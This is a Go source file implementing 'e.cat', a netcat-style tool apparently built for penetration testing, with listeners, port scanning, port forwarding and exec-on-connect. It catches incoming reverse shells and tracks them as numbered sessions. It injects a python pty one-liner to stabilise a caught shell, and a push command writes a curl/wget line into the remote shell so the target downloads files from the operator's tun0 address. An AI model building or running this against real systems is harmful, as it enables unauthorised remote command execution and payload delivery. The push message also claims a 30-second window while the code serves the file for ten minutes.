package main

import (
	"flag"
	"fmt"
	"io"
	"net"
	"net/http"
	"os"
	"os/exec"
	"path/filepath"
	"strconv"
	"strings"
	"sync"
	"syscall"
	"time"
)

// ---------------------------------------------------------------------------
// e.cat — native netcat/ncat alternative (stdlib only).
// Incoming connections are exposed as shells sh1, sh2, ... (not jobs).
// The system nc binary is never touched.
// ---------------------------------------------------------------------------

type netShell struct {
	id       int
	conn     net.Conn
	remote   string
	created  time.Time
	buf      *lockedBuf
	alive    bool
	execMode bool // -e/-c: process owns the conn, no reader goroutine
	listenID int  // owning listener job id (0 = standalone client)
	done     chan struct{}
	mu       sync.Mutex
}

var (
	shells   []*netShell
	shSeq    int
	shellsMu sync.Mutex
)

func shellsList() []*netShell {
	shellsMu.Lock()
	defer shellsMu.Unlock()
	out := make([]*netShell, len(shells))
	copy(out, shells)
	return out
}

func findShell(id int) *netShell {
	shellsMu.Lock()
	defer shellsMu.Unlock()
	for _, s := range shells {
		if s.id == id {
			return s
		}
	}
	return nil
}

func removeShell(s *netShell) {
	shellsMu.Lock()
	defer shellsMu.Unlock()
	for i, x := range shells {
		if x == s {
			shells = append(shells[:i], shells[i+1:]...)
			return
		}
	}
}

func (s *netShell) running() bool {
	select {
	case <-s.done:
		return false
	default:
		return true
	}
}

func (s *netShell) close() {
	s.mu.Lock()
	if s.alive {
		s.alive = false
		s.conn.Close()
		close(s.done)
	}
	s.mu.Unlock()
}

// addShell registers a new accepted connection as shN and starts its reader.
func addShell(conn net.Conn, listenID int, execMode bool, tty, broker bool, iFile, oFile string) *netShell {
	shellsMu.Lock()
	shSeq++
	id := shSeq
	s := &netShell{
		id: id, conn: conn, remote: conn.RemoteAddr().String(),
		created: time.Now(), buf: &lockedBuf{}, alive: true,
		execMode: execMode, listenID: listenID, done: make(chan struct{}),
	}
	shells = append(shells, s)
	shellsMu.Unlock()

	notifyJob(fmt.Sprintf("shell sh%d from %s", id, s.remote))
	desktopNotify("e.bat — new shell", fmt.Sprintf("sh%d from %s", id, s.remote))
	info("shell sh%d from %s (attach: sh%d | detach: Ctrl+G)", id, s.remote, id)

	if tty {
		conn.Write([]byte(ttyBootstrap()))
	}
	if iFile != "" {
		if f, ferr := os.Open(iFile); ferr == nil {
			go func() {
				io.Copy(conn, f)
				f.Close()
				if tc, ok := conn.(*net.TCPConn); ok {
					tc.CloseWrite()
				}
			}()
		} else {
			errp("e.cat: -i: %v", ferr)
		}
	}

	if !execMode {
		var of *os.File
		if oFile != "" {
			of, _ = os.Create(oFile)
		}
		go func() {
			tmp := make([]byte, 4096)
			for {
				n, rerr := conn.Read(tmp)
				if n > 0 {
					s.buf.Write(tmp[:n])
					if of != nil {
						of.Write(tmp[:n])
					}
					if logging && logFile != nil {
						logFile.Write(tmp[:n])
					}
					if broker {
						broadcastShell(listenID, s, tmp[:n])
					}
				}
				if rerr != nil {
					if of != nil {
						of.Close()
					}
					s.close()
					notifyJob(fmt.Sprintf("shell sh%d closed", id))
					return
				}
			}
		}()
	}
	return s
}

// broadcastShell relays data from one client to every other client of the
// same listener (--broker chat mode).
func broadcastShell(listenID int, from *netShell, data []byte) {
	for _, o := range shellsList() {
		if o.listenID != listenID || o == from || !o.running() {
			continue
		}
		o.mu.Lock()
		if o.alive {
			o.conn.Write(data)
		}
		o.mu.Unlock()
	}
}

// ---------------------------------------------------------------------------
// argument preprocessing
// ---------------------------------------------------------------------------

var valueFlags = map[byte]bool{'p': true, 'w': true, 'e': true, 'c': true, 'i': true, 'o': true, 'L': true}

// expandShortFlags expands clustered short flags: -lvnp4444 -> -l -v -n -p 4444
func expandShortFlags(args []string) []string {
	var out []string
	for _, a := range args {
		if len(a) > 2 && a[0] == '-' && a[1] != '-' {
			body := a[1:]
			if valueFlags[body[0]] {
				out = append(out, "-"+string(body[0]), body[1:])
				continue
			}
			for i := 0; i < len(body); i++ {
				c := body[i]
				if valueFlags[c] {
					if i+1 < len(body) {
						out = append(out, "-"+string(c), body[i+1:])
					} else {
						out = append(out, "-"+string(c))
					}
					break
				}
				out = append(out, "-"+string(c))
			}
			continue
		}
		out = append(out, a)
	}
	return out
}

// reorderArgs moves every flag (with its value) in front of positional args so
// both `e.cat -zv host 80` and `e.cat host 80 -zv` parse.
func reorderArgs(args []string) []string {
	var flags, pos []string
	for i := 0; i < len(args); i++ {
		a := args[i]
		if len(a) > 1 && a[0] == '-' && a != "--" {
			flags = append(flags, a)
			if !strings.HasPrefix(a, "--") && len(a) == 2 && valueFlags[a[1]] {
				if i+1 < len(args) {
					flags = append(flags, args[i+1])
					i++
				}
			}
			continue
		}
		pos = append(pos, a)
	}
	return append(flags, pos...)
}

// extractRedirects turns `< file` / `> file` into -i/-o so the e.bat parser
// (which keeps < and > as separate tokens) forwards them cleanly.
func extractRedirects(args []string) []string {
	var out []string
	for i := 0; i < len(args); i++ {
		a := args[i]
		if a == "<" || a == ">" {
			if i+1 < len(args) {
				if a == "<" {
					out = append(out, "-i", args[i+1])
				} else {
					out = append(out, "-o", args[i+1])
				}
				i++
			}
			continue
		}
		out = append(out, a)
	}
	return out
}

func parsePortSpec(s string) []int {
	var ports []int
	for _, part := range strings.Split(s, ",") {
		part = strings.TrimSpace(part)
		if part == "" {
			continue
		}
		if strings.Contains(part, "-") {
			ab := strings.SplitN(part, "-", 2)
			lo, _ := strconv.Atoi(strings.TrimSpace(ab[0]))
			hi, _ := strconv.Atoi(strings.TrimSpace(ab[1]))
			for p := lo; p <= hi; p++ {
				ports = append(ports, p)
			}
			continue
		}
		if p, err := strconv.Atoi(part); err == nil {
			ports = append(ports, p)
		}
	}
	return ports
}

// ---------------------------------------------------------------------------
// entry point
// ---------------------------------------------------------------------------

func usage() {
	fmt.Println(`e.cat — native netcat/ncat alternative (stdlib only)

  e.cat <host> <port>              TCP client
  e.cat -l [-p <port>]             multi-accept listener (port stays open)
  e.cat -u ...                     UDP mode
  e.cat -U <socket> -l             unix-socket listener
  e.cat -z <host> <port|list|range>  zero-I/O port scan (1-1000, 80,443)
  e.cat -e <cmd> | -c <cmd>        bind/reverse exec on connect
  e.cat -L <host:port> -l -p <p>   TCP port forwarder
  e.cat --broker -l -p <p>         chat relay between clients
  e.cat --tty -l -p <p>            auto-stabilize incoming shell

flags:
  -l -p <port> -u -U -z -w <sec> -v -n -k -s <src>
  -4 -6 -N -q -i <file> -o <file> -e <cmd> -c <cmd> -L <host:port>
  --broker --tty --help
clusters: -lvnp4444, -zv host 80 (flags before/after positionals)`)
}

func cmdEcat(args []string) {
	args = extractRedirects(args)
	expanded := reorderArgs(expandShortFlags(args))

	fs := flag.NewFlagSet("e.cat", flag.ContinueOnError)
	fs.SetOutput(io.Discard)
	l := fs.Bool("l", false, "listen mode")
	p := fs.Int("p", 0, "local port")
	u := fs.Bool("u", false, "UDP")
	unix := fs.Bool("U", false, "unix socket")
	z := fs.Bool("z", false, "zero-I/O port scan")
	w := fs.Int("w", 0, "timeout in seconds")
	v := fs.Bool("v", false, "verbose")
	n := fs.Bool("n", false, "no DNS resolution")
	k := fs.Bool("k", false, "keep-open (default for listener)")
	eCmd := fs.String("e", "", "execute program on connect")
	cCmd := fs.String("c", "", "execute shell command on connect")
	iFile := fs.String("i", "", "read file into socket")
	oFile := fs.String("o", "", "write socket to file")
	fwd := fs.String("L", "", "forward to host:port")
	src := fs.String("s", "", "source address/interface")
	four := fs.Bool("4", false, "IPv4 only")
	six := fs.Bool("6", false, "IPv6 only")
	noshut := fs.Bool("N", false, "shutdown write after stdin EOF")
	quit := fs.Bool("q", false, "listener quits after first client")
	broker := fs.Bool("broker", false, "chat relay server")
	chat := fs.Bool("chat", false, "alias for --broker")
	tty := fs.Bool("tty", false, "stabilize incoming shell")
	help := fs.Bool("help", false, "show help")
	if err := fs.Parse(expanded); err != nil {
		return
	}
	if *help {
		usage()
		return
	}
	_ = n
	_ = k
	_ = noshut
	brokerOn := *broker || *chat
	pos := fs.Args()

	timeout := time.Duration(*w) * time.Second
	network := "tcp"
	if *u {
		network = "udp"
	}
	if *unix {
		network = "unix"
	}
	if *four {
		network = "tcp4"
		if *u {
			network = "udp4"
		}
	}
	if *six {
		network = "tcp6"
		if *u {
			network = "udp6"
		}
	}

	// host / port from positionals
	port := *p
	host := ""
	if len(pos) > 0 {
		if *p == 0 && len(pos) >= 2 {
			host = pos[0]
			if pp, err := strconv.Atoi(pos[1]); err == nil {
				port = pp
			}
		} else if *p == 0 && len(pos) == 1 {
			if pp, err := strconv.Atoi(pos[0]); err == nil {
				port = pp
			} else {
				host = pos[0]
			}
		}
	}

	switch {
	case *z:
		scanPorts(pos, timeout, *v)
	case *fwd != "":
		startForward(port, *fwd, *v)
	case *l:
		startListener(host, port, network, *v, *eCmd, *cCmd, *tty, brokerOn, *iFile, *oFile, *src, *quit)
	default:
		if host == "" || (port == 0 && network != "unix") {
			warn("usage: e.cat [-lvnpuzw] <host> <port> | e.cat -l [-p port] | e.cat --help")
			return
		}
		runClient(network, host, port, timeout, *v, *iFile, *oFile, *eCmd, *cCmd, *src)
	}
}

func cmdCatch(args []string) {
	if len(args) < 1 {
		warn("usage: catch <port>")
		return
	}
	port, err := strconv.Atoi(args[0])
	if err != nil {
		warn("usage: catch <port>")
		return
	}
	cmdEcat([]string{"-l", "-v", "-p", strconv.Itoa(port)})
}

// ---------------------------------------------------------------------------
// client
// ---------------------------------------------------------------------------

func runClient(network, host string, port int, timeout time.Duration, verbose bool, iFile, oFile, eCmd, cCmd, src string) {
	addr := host
	if network != "unix" {
		addr = net.JoinHostPort(host, strconv.Itoa(port))
	}
	d := timeout
	if d == 0 {
		d = 10 * time.Second
	}
	start := time.Now()
	dialer := net.Dialer{Timeout: d}
	if src != "" {
		if ta, err := net.ResolveTCPAddr("tcp", src+":0"); err == nil {
			dialer.LocalAddr = ta
		}
	}
	conn, err := dialer.Dial(network, addr)
	if err != nil {
		errp("e.cat: connect %s: %v", addr, err)
		return
	}
	if verbose {
		info("e.cat: connected to %s in %v", addr, time.Since(start).Round(time.Millisecond))
	}
	logLine("$ e.cat %s %d", host, port)

	if eCmd != "" || cCmd != "" {
		runExec(conn, eCmd, cCmd)
		return
	}
	if iFile != "" {
		f, ferr := os.Open(iFile)
		if ferr == nil {
			go func() {
				io.Copy(conn, f)
				f.Close()
				if tc, ok := conn.(*net.TCPConn); ok {
					tc.CloseWrite()
				}
			}()
		} else {
			errp("e.cat: -i: %v", ferr)
		}
	}
	var of *os.File
	if oFile != "" {
		f, ferr := os.Create(oFile)
		if ferr == nil {
			of = f
			defer f.Close()
		} else {
			errp("e.cat: -o: %v", ferr)
		}
	}
	attachConn(conn, 0, false, of)
}

// ---------------------------------------------------------------------------
// listener
// ---------------------------------------------------------------------------

func startListener(host string, port int, network string, verbose bool, eCmd, cCmd string, tty, broker bool, iFile, oFile, src string, quit bool) {
	if network != "unix" && port == 0 {
		warn("e.cat: listen needs a port (-p <port> or positional)")
		return
	}
	addr := fmt.Sprintf(":%d", port)
	if network == "unix" {
		addr = host
	} else if src != "" {
		addr = net.JoinHostPort(src, strconv.Itoa(port))
	} else if network == "tcp6" || network == "udp6" {
		addr = fmt.Sprintf("[::]:%d", port)
	}
	j := &job{id: jobSeq, line: fmt.Sprintf("e.cat -l %s %d", network, port), session: curSession, buf: &lockedBuf{}, kind: "listen", done: make(chan struct{})}
	jobSeq++

	if network == "udp" || network == "udp4" || network == "udp6" {
		pc, err := net.ListenPacket(network, addr)
		if err != nil {
			errp("e.cat: listen %s: %v", addr, err)
			return
		}
		j.pc = pc
		jobs = append(jobs, j)
		if verbose {
			info("e.cat: listening UDP %s (job [%d])", addr, j.id)
		}
		go udpAcceptLoop(j, pc, eCmd, cCmd, tty, iFile, oFile)
	} else {
		ln, err := net.Listen(network, addr)
		if err != nil {
			errp("e.cat: listen %s: %v", addr, err)
			return
		}
		j.ln = ln
		jobs = append(jobs, j)
		if verbose {
			info("e.cat: listening %s %s (job [%d], multi-accept)", network, addr, j.id)
		}
		logLine("$ e.cat -l %d", port)
		go tcpAcceptLoop(j, ln, eCmd, cCmd, tty, broker, iFile, oFile, quit)
	}
}

func tcpAcceptLoop(j *job, ln net.Listener, eCmd, cCmd string, tty, broker bool, iFile, oFile string, quit bool) {
	for {
		conn, err := ln.Accept()
		if err != nil {
			close(j.done)
			return
		}
		execMode := eCmd != "" || cCmd != ""
		s := addShell(conn, j.id, execMode, tty, broker, iFile, oFile)
		if execMode {
			go runExec(conn, eCmd, cCmd)
		}
		if quit {
			conn.Close()
			close(j.done)
			return
		}
		_ = s
	}
}

func udpAcceptLoop(j *job, pc net.PacketConn, eCmd, cCmd string, tty bool, iFile, oFile string) {
	buf := make([]byte, 4096)
	for {
		n, raddr, err := pc.ReadFrom(buf)
		if err != nil {
			close(j.done)
			return
		}
		conn := &udpConn{PacketConn: pc, raddr: raddr}
		s := addShell(conn, j.id, false, tty, false, iFile, oFile)
		s.buf.Write(buf[:n])
	}
}

// udpConn adapts a PacketConn+remote into a net.Conn for a single peer.
type udpConn struct {
	net.PacketConn
	raddr net.Addr
}

func (c *udpConn) Read(b []byte) (int, error) {
	n, _, err := c.PacketConn.ReadFrom(b)
	return n, err
}
func (c *udpConn) Write(b []byte) (int, error) { return c.PacketConn.WriteTo(b, c.raddr) }
func (c *udpConn) Close() error                { return nil }
func (c *udpConn) LocalAddr() net.Addr         { return c.PacketConn.LocalAddr() }
func (c *udpConn) RemoteAddr() net.Addr        { return c.raddr }
func (c *udpConn) SetDeadline(t time.Time) error {
	return c.PacketConn.SetDeadline(t)
}

// ---------------------------------------------------------------------------
// exec (-e / -c)
// ---------------------------------------------------------------------------

// ttyBootstrap returns a one-liner that upgrades the incoming connection to a
// full interactive TTY, trying python3, python, script and plain bash.
func ttyBootstrap() string {
	return "export TERM=xterm; stty rows 24 cols 80 2>/dev/null; " +
		"python3 -c 'import pty;pty.spawn(\"/bin/bash\")' 2>/dev/null || " +
		"python -c 'import pty;pty.spawn(\"/bin/bash\")' 2>/dev/null || " +
		"script -qc /bin/bash /dev/null 2>/dev/null || /bin/bash\n"
}

// parseCmd splits a command string honouring single/double quotes and
// backslash escapes (for -e).
func parseCmd(s string) []string {
	var out []string
	var cur strings.Builder
	var quote rune
	esc := false
	flush := func() {
		if cur.Len() > 0 {
			out = append(out, cur.String())
			cur.Reset()
		}
	}
	for _, r := range s {
		if esc {
			cur.WriteRune(r)
			esc = false
			continue
		}
		switch {
		case r == '\\' && quote != '\'':
			esc = true
		case quote != 0:
			if r == quote {
				quote = 0
			} else {
				cur.WriteRune(r)
			}
		case r == '\'' || r == '"':
			quote = r
		case r == ' ' || r == '\t':
			flush()
		default:
			cur.WriteRune(r)
		}
	}
	flush()
	return out
}

func runExec(conn net.Conn, eCmd, cCmd string) {
	var cmd *exec.Cmd
	if cCmd != "" {
		cmd = exec.Command("/bin/sh", "-c", cCmd)
	} else {
		parts := parseCmd(eCmd)
		if len(parts) == 0 {
			return
		}
		cmd = exec.Command(parts[0], parts[1:]...)
	}
	cmd.Stdin = conn
	cmd.Stdout = conn
	cmd.Stderr = conn
	if err := cmd.Run(); err != nil {
		conn.Close()
	}
}

// ---------------------------------------------------------------------------
// port forward (-L)
// ---------------------------------------------------------------------------

func startForward(port int, target string, verbose bool) {
	if port == 0 || target == "" {
		warn("usage: e.cat -L <host:port> -l -p <port>")
		return
	}
	ln, err := net.Listen("tcp", fmt.Sprintf(":%d", port))
	if err != nil {
		errp("e.cat: forward listen: %v", err)
		return
	}
	j := &job{id: jobSeq, line: fmt.Sprintf("e.cat -L %s :%d", target, port), session: curSession, buf: &lockedBuf{}, kind: "forward", ln: ln, done: make(chan struct{})}
	jobSeq++
	jobs = append(jobs, j)
	if verbose {
		info("e.cat: forwarding :%d -> %s (job [%d])", port, target, j.id)
	}
	go func() {
		for {
			in, err := ln.Accept()
			if err != nil {
				close(j.done)
				return
			}
			go func(in net.Conn) {
				out, err := net.Dial("tcp", target)
				if err != nil {
					in.Close()
					return
				}
				var wg sync.WaitGroup
				wg.Add(2)
				go func() { io.Copy(out, in); wg.Done() }()
				go func() { io.Copy(in, out); wg.Done() }()
				wg.Wait()
				in.Close()
				out.Close()
			}(in)
		}
	}()
}

// ---------------------------------------------------------------------------
// zero-I/O scan (-z)
// ---------------------------------------------------------------------------

var commonPorts = map[int]string{
	21: "ftp", 22: "ssh", 23: "telnet", 25: "smtp", 53: "domain",
	80: "http", 110: "pop3", 111: "rpcbind", 135: "msrpc", 139: "netbios-ssn",
	143: "imap", 443: "https", 445: "microsoft-ds", 465: "smtps", 587: "submission",
	993: "imaps", 995: "pop3s", 1433: "ms-sql-s", 1521: "oracle", 3306: "mysql",
	3389: "ms-wbt-server", 5432: "postgresql", 5900: "vnc", 6379: "redis",
	8080: "http-proxy", 8443: "https-alt", 9200: "elasticsearch", 27017: "mongodb",
}

func scanPorts(pos []string, timeout time.Duration, verbose bool) {
	if len(pos) < 2 {
		warn("usage: e.cat -z <host> <port|range|list>")
		return
	}
	host := pos[0]
	ports := parsePortSpec(pos[1])
	if len(ports) == 0 {
		warn("e.cat: no ports parsed from %q", pos[1])
		return
	}
	if timeout == 0 {
		timeout = 2 * time.Second
	}
	sem := make(chan struct{}, 500)
	var wg sync.WaitGroup
	var mu sync.Mutex
	open := 0
	for _, p := range ports {
		wg.Add(1)
		sem <- struct{}{}
		go func(p int) {
			defer wg.Done()
			defer func() { <-sem }()
			addr := net.JoinHostPort(host, strconv.Itoa(p))
			c, err := net.DialTimeout("tcp", addr, timeout)
			if err == nil {
				c.Close()
				mu.Lock()
				open++
				mu.Unlock()
				svc := commonPorts[p]
				if svc != "" {
					fmt.Printf("  %s/tcp open  %s\n", addr, svc)
				} else {
					fmt.Printf("  %s/tcp open\n", addr)
				}
			} else if verbose {
				fmt.Printf("  %s/tcp closed\n", addr)
			}
		}(p)
	}
	wg.Wait()
	info("e.cat: %d/%d ports open on %s", open, len(ports), host)
}

// ---------------------------------------------------------------------------
// attach (fg shN / interactive client)
// ---------------------------------------------------------------------------

func attachConn(conn net.Conn, shellID int, execMode bool, outFile *os.File) {
	restore, err := makeRaw()
	if err != nil {
		io.Copy(os.Stdout, conn)
		return
	}
	defer restore()

	fd := int(os.Stdin.Fd())
	syscall.SetNonblock(fd, true)
	defer syscall.SetNonblock(fd, false)

	var s *netShell
	if shellID > 0 {
		s = findShell(shellID)
	}
	shown := 0
	emit := func() {
		if s == nil {
			return
		}
		str := s.buf.String()
		if len(str) <= shown {
			return
		}
		chunk := strings.ReplaceAll(str[shown:], "\r\n", "\n")
		chunk = strings.ReplaceAll(chunk, "\n", "\r\n")
		fmt.Print(chunk)
		shown = len(str)
	}
	if s != nil {
		fmt.Printf("%s(attached sh%d; input forwarded; detach: Ctrl+G)%s\r\n", cDim, s.id, cReset)
	} else {
		fmt.Printf("%s(connected; detach: Ctrl+G)%s\r\n", cDim, cReset)
	}
	emit()

	detached := false
	for {
		var b [64]byte
		if n, _ := syscall.Read(fd, b[:]); n > 0 {
			for i := 0; i < n; i++ {
				if b[i] == detachKey {
					detached = true
					continue
				}
				conn.Write(b[i : i+1])
			}
		}
		if execMode || s == nil {
			// exec/client: stream conn directly
			tmp := make([]byte, 4096)
			if n, rerr := conn.Read(tmp); n > 0 {
				os.Stdout.Write(tmp[:n])
				if outFile != nil {
					outFile.Write(tmp[:n])
				}
			} else if rerr != nil {
				break
			}
		} else {
			emit()
			if !s.running() {
				emit()
				break
			}
		}
		if detached {
			break
		}
		time.Sleep(30 * time.Millisecond)
	}
	if s != nil && !s.running() {
		info("shell sh%d closed.", s.id)
	} else if detached {
		if s != nil {
			info("detached; sh%d keeps running. reattach: sh%d | out sh%d", s.id, s.id, s.id)
		} else {
			info("detached.")
		}
	}
}

func cmdShellAttach(id int) {
	s := findShell(id)
	if s == nil {
		warn("no such shell: sh%d", id)
		return
	}
	if !s.running() {
		fmt.Print(s.buf.String())
		info("shell sh%d already closed.", id)
		return
	}
	attachConn(s.conn, id, s.execMode, nil)
}

// ---------------------------------------------------------------------------
// shell management commands
// ---------------------------------------------------------------------------

func cmdShells(args []string) {
	list := shellsList()
	if len(list) == 0 {
		fmt.Println(cDim + "(no shells)" + cReset)
		return
	}
	fmt.Printf("%sShells:%s\n", cBold, cReset)
	for _, s := range list {
		st := cGreen + "alive" + cReset
		if !s.running() {
			st = cDim + "closed" + cReset
		}
		kind := "tcp"
		if s.execMode {
			kind = "exec"
		}
		fmt.Printf("  sh%-3d %-5s %-22s %s\n", s.id, kind, s.remote, st)
	}
	fmt.Printf("%sattach: shN | out shN | send shN <cmd> | push shN <file> | kill shN%s\n", cDim, cReset)
}

func cmdShellOut(args []string) {
	if len(args) < 1 {
		warn("usage: out shN")
		return
	}
	id, err := strconv.Atoi(strings.TrimPrefix(args[0], "sh"))
	if err != nil {
		warn("usage: out shN")
		return
	}
	s := findShell(id)
	if s == nil {
		warn("no such shell: sh%d", id)
		return
	}
	if s.execMode {
		fmt.Println(cDim + "(exec mode: output goes straight to the socket)" + cReset)
		return
	}
	fmt.Print(s.buf.String())
}

func cmdShellKill(args []string) {
	if len(args) < 1 {
		warn("usage: kill shN")
		return
	}
	id, err := strconv.Atoi(strings.TrimPrefix(args[0], "sh"))
	if err != nil {
		warn("usage: kill shN")
		return
	}
	s := findShell(id)
	if s == nil {
		warn("no such shell: sh%d", id)
		return
	}
	s.close()
	removeShell(s)
	info("shell sh%d closed.", id)
}

func cmdShellSend(args []string) {
	if len(args) < 2 {
		warn("usage: send shN <command>")
		return
	}
	id, err := strconv.Atoi(strings.TrimPrefix(args[0], "sh"))
	if err != nil {
		warn("usage: send shN <command>")
		return
	}
	s := findShell(id)
	if s == nil {
		warn("no such shell: sh%d", id)
		return
	}
	s.mu.Lock()
	_, werr := s.conn.Write([]byte(strings.Join(args[1:], " ") + "\n"))
	s.mu.Unlock()
	if werr != nil {
		errp("send sh%d: %v", id, werr)
	}
}

// ---------------------------------------------------------------------------
// push <shN> <local_file> [remote_path]
// ---------------------------------------------------------------------------

func localIP() string {
	ifs, _ := net.Interfaces()
	prefer := map[string]bool{"tun0": true, "tap0": true, "wg0": true}
	var fallback string
	for _, ifc := range ifs {
		if ifc.Flags&net.FlagUp == 0 || ifc.Flags&net.FlagLoopback != 0 {
			continue
		}
		addrs, _ := ifc.Addrs()
		for _, a := range addrs {
			var ip net.IP
			switch v := a.(type) {
			case *net.IPNet:
				ip = v.IP
			case *net.IPAddr:
				ip = v.IP
			}
			if ip == nil || ip.To4() == nil {
				continue
			}
			if prefer[ifc.Name] {
				return ip.String()
			}
			if fallback == "" {
				fallback = ip.String()
			}
		}
	}
	return fallback
}

func cmdPush(args []string) {
	if len(args) < 2 {
		warn("usage: push shN <local_file> [remote_path]")
		return
	}
	id, err := strconv.Atoi(strings.TrimPrefix(args[0], "sh"))
	if err != nil {
		warn("usage: push shN <local_file> [remote_path]")
		return
	}
	s := findShell(id)
	if s == nil {
		warn("no such shell: sh%d", id)
		return
	}
	local := args[1]
	if _, err := os.Stat(local); err != nil {
		errp("push: %v", err)
		return
	}
	name := filepath.Base(local)
	remote := "/tmp/" + name
	if len(args) >= 3 {
		remote = args[2]
	}
	ip := localIP()
	if ip == "" {
		errp("push: no local IP found")
		return
	}
	ln, err := net.Listen("tcp", ":0")
	if err != nil {
		errp("push: %v", err)
		return
	}
	port := ln.Addr().(*net.TCPAddr).Port
	srv := &http.Server{Handler: http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		http.ServeFile(w, r, local)
	})}
	go srv.Serve(ln)
	info("push: serving http://%s:%d/%s -> %s (30s)", ip, port, name, remote)
	url := fmt.Sprintf("http://%s:%d/%s", ip, port, name)
	cmd := fmt.Sprintf("curl -s %s -o %s || wget -q %s -O %s\n", url, remote, url, remote)
	s.mu.Lock()
	s.conn.Write([]byte(cmd))
	s.mu.Unlock()

	go func() {
		time.Sleep(10 * time.Minute)
		srv.Close()
	}()
}
